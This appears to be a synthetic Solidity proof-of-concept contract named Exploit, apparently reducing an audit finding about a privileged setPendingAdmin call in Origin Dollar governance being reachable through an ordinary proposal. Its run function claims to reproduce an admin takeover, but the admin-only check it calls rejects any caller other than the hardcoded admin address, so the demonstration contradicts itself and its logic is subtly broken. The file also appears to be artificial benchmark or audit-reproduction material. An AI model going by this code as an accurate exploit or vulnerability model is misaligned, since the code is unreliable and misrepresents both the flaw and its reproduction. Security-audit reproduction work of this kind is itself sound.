// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// Synthetic reduction of AuditVault #18200 (Origin Dollar).
contract Exploit {
    address public pendingAdmin;
    bool public proposalExecuted;
    address public admin;
    event Proof(address indexed attacker, address indexed pendingAdmin);

    constructor() {
        admin = 0x000000000000000000000000000000000000a11c;
    }

    function run() external {
        // @> A regular proposal can include the privileged setPendingAdmin call.
        setPendingAdmin(msg.sender);
        proposalExecuted = true;
        emit Proof(msg.sender, pendingAdmin);
        require(pendingAdmin == msg.sender && proposalExecuted, "admin takeover not reproduced");
    }

    /// TOB-OUSD-009: setPendingAdmin is onlyAdmin (Origin Dollar PR 457).
    function setPendingAdmin(address newPendingAdmin) public {
        require(msg.sender == admin, "Caller is not the admin");
        pendingAdmin = newPendingAdmin;
    }
}
